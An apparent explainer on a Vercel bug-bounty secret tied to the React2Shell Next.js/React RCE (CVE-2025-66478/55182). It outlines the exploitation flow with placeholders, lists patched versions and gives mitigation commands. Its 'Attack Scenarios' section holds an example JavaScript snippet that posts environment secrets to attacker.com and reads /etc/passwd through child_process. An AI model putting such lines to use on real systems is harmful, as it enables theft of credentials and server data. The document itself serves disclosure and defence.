# VERCEL_PLATFORM_PROTECTION Environment Variable

## Overview

`VERCEL_PLATFORM_PROTECTION` is a **secret environment variable** used by Vercel as part of their bug bounty program to validate successful exploitation of CVE-2025-66478 (React 2 Shell vulnerability).

---

## Purpose

### Primary Function
- **Security Testing Target**: Acts as a proof-of-concept target for ethical hackers
- **WAF Bypass Validation**: Confirms successful bypass of Vercel's Web Application Firewall (WAF) rules
- **Bounty Eligibility**: Required to be retrieved for bug bounty reward eligibility

### Context
This environment variable is set in a **dedicated testing environment** provided by Vercel on their HackerOne bug bounty program specifically for CVE-2025-55182 / CVE-2025-66478 research.

---

## Bug Bounty Program Details

### Program Information
- **Platform**: HackerOne
- **Program Name**: Vercel Platform Protection Bug Bounty
- **Target Vulnerability**: CVE-2025-55182 (React) / CVE-2025-66478 (Next.js)
- **Maximum Bounty**: Up to **$50,000** for critical vulnerabilities

### Eligibility Requirements
To receive a bounty reward, security researchers must:

1. ✅ Successfully bypass Vercel's WAF rules
2. ✅ Exploit the CVE-2025-66478 vulnerability
3. ✅ **Retrieve the `VERCEL_PLATFORM_PROTECTION` secret value**
4. ✅ Provide proof of successful exploitation

**Important**: Reports that do NOT demonstrate successful retrieval of this secret will be **rejected**.

---

## Technical Details

### Environment Variable Characteristics

| Property | Value |
|----------|-------|
| **Name** | `VERCEL_PLATFORM_PROTECTION` |
| **Type** | Secret/Confidential String |
| **Location** | Testing environment only (HackerOne program) |
| **Purpose** | Proof of exploitation |
| **Access Method** | Remote Code Execution (RCE) via CVE-2025-66478 |

### How It Works

```mermaid
graph LR
    A[Attacker] -->|Crafts Malicious Request| B[Vercel WAF]
    B -->|Bypass Attempt| C{WAF Rules}
    C -->|Blocked| D[Request Denied]
    C -->|Bypassed| E[Next.js Application]
    E -->|RCE Exploit| F[Server Environment]
    F -->|Access| G[VERCEL_PLATFORM_PROTECTION]
    G -->|Retrieve Secret| H[Bounty Eligible]
```

### Exploitation Flow

```bash
# Step 1: Craft malicious RSC Flight protocol payload
POST /api/endpoint HTTP/1.1
Host: test-app.vercel.app
Content-Type: text/x-component

[Malicious serialized payload]

# Step 2: Bypass WAF detection
# (Various obfuscation techniques)

# Step 3: Achieve RCE on server
# Execute code to read environment variables

# Step 4: Extract the secret
process.env.VERCEL_PLATFORM_PROTECTION
# Returns: [SECRET_VALUE]

# Step 5: Submit to HackerOne with proof
```

---

## Vercel's Platform Protection

### Defense Mechanisms

Vercel has implemented multiple layers of protection:

1. **Web Application Firewall (WAF)**
   - Automatically blocks known malicious request patterns
   - Signature-based detection for CVE-2025-66478 exploits
   - Real-time threat intelligence updates

2. **Default Blocks**
   - New deployments of vulnerable Next.js versions are blocked by default
   - Automatic protection for projects hosted on Vercel platform

3. **Monitoring & Detection**
   - Active monitoring for exploitation attempts
   - Logging and alerting for suspicious RSC Flight protocol requests

### Important Note from Vercel

> ⚠️ **Platform protections are defense-in-depth measures only**
> 
> These WAF rules do NOT eliminate the need to upgrade to patched versions. Users MUST update their Next.js applications to secure versions for complete protection.

---

## Recommended Patched Versions

### Next.js Updates

| Vulnerable Version | Patched Version |
|-------------------|-----------------|
| 15.0.0 - 15.0.4 | **15.0.5** |
| 15.1.0 - 15.1.8 | **15.1.9** |
| 15.2.0 - 15.2.5 | **15.2.6** |
| 15.3.0 - 15.3.5 | **15.3.6** |
| 15.4.0 - 15.4.7 | **15.4.8** |
| 15.5.0 - 15.5.6 | **15.5.7** |
| 16.0.0 - 16.0.6 | **16.0.7** |
| 14.3.0-canary.77+ | Downgrade to 14.2.x or upgrade to 15.0.5+ |

### React Server Components

| Package | Vulnerable | Patched |
|---------|-----------|---------|
| react-server-dom-webpack | 19.0.0, 19.1.0, 19.1.1, 19.2.0 | 19.0.1, 19.1.2, 19.2.1 |
| react-server-dom-parcel | 19.0.0, 19.1.0, 19.1.1, 19.2.0 | 19.0.1, 19.1.2, 19.2.1 |
| react-server-dom-turbopack | 19.0.0, 19.1.0, 19.1.1, 19.2.0 | 19.0.1, 19.1.2, 19.2.1 |

---

## Security Implications

### Why This Matters

1. **Critical Severity**: CVSS 10.0/10.0 - Maximum severity rating
2. **Unauthenticated RCE**: No authentication required for exploitation
3. **Default Configurations Vulnerable**: Affects standard Next.js App Router setups
4. **Public Exploits Available**: Proof-of-concept code is publicly accessible
5. **Active Exploitation**: Reports of in-the-wild exploitation

### Attack Scenarios

```javascript
// Example: What an attacker could do after RCE
const secret = process.env.VERCEL_PLATFORM_PROTECTION;
const dbPassword = process.env.DATABASE_PASSWORD;
const apiKeys = process.env.API_KEY;

// Exfiltrate sensitive data
fetch('https://attacker.com/exfil', {
  method: 'POST',
  body: JSON.stringify({ secret, dbPassword, apiKeys })
});

// Or execute arbitrary commands
const { exec } = require('child_process');
exec('cat /etc/passwd', (err, stdout) => {
  // Send system information to attacker
});
```

---

## Mitigation Steps

### Immediate Actions

1. **Scan Your Projects**
   ```bash
   npx fix-react2shell-next
   ```

2. **Apply Patches**
   ```bash
   npx fix-react2shell-next --fix
   ```

3. **Verify Fix**
   ```bash
   npx fix-react2shell-next --json
   ```

4. **Update Dependencies**
   ```bash
   npm install next@16.0.7 react@19.0.1 react-dom@19.0.1
   ```

### Long-Term Security

- ✅ Enable automated dependency scanning (Dependabot, Snyk, etc.)
- ✅ Implement CI/CD security checks
- ✅ Regular security audits: `npm audit`
- ✅ Monitor Vercel security advisories
- ✅ Use exact version pinning for critical dependencies
- ✅ Implement least privilege for Node.js processes

---

## References

### Official Sources

1. **Vercel Security Advisory**
   - https://vercel.com/blog/security-update-cve-2025-66478

2. **Next.js Blog Post**
   - https://nextjs.org/blog/CVE-2025-66478

3. **HackerOne Bug Bounty Program**
   - https://hackerone.com/vercel-platform-protection
   - Bounty Range: Up to $50,000

4. **National Vulnerability Database**
   - CVE-2025-66478 (Next.js)
   - CVE-2025-55182 (React - upstream)

5. **React2Shell Research**
   - https://react2shell.com
   - Discovered by: Lachlan Davidson

### Related CVEs

- **CVE-2025-66478**: Next.js RCE vulnerability
- **CVE-2025-55182**: React Server Components RCE (upstream root cause)

---

## Summary

The `VERCEL_PLATFORM_PROTECTION` environment variable serves as a **critical security testing mechanism** in Vercel's bug bounty program. Its successful retrieval demonstrates:

- ✅ Bypass of Vercel's WAF protections
- ✅ Successful exploitation of CVE-2025-66478
- ✅ Remote code execution capability
- ✅ Access to server environment variables

**For Production Applications**: This variable is NOT present in normal deployments. It exists ONLY in the HackerOne testing environment to validate security research.

**Action Required**: All Next.js users should immediately update to patched versions using the `fix-react2shell-next` tool or manual upgrades.

---

## Disclaimer

This document is for **educational and security research purposes only**. Unauthorized access to systems, exploitation of vulnerabilities, or retrieval of secrets without explicit permission is illegal and unethical.

Only participate in bug bounty programs with proper authorization through official channels like HackerOne.

---

**Last Updated**: December 6, 2025  
**Document Version**: 1.0  
**Status**: Active Vulnerability - Patches Available
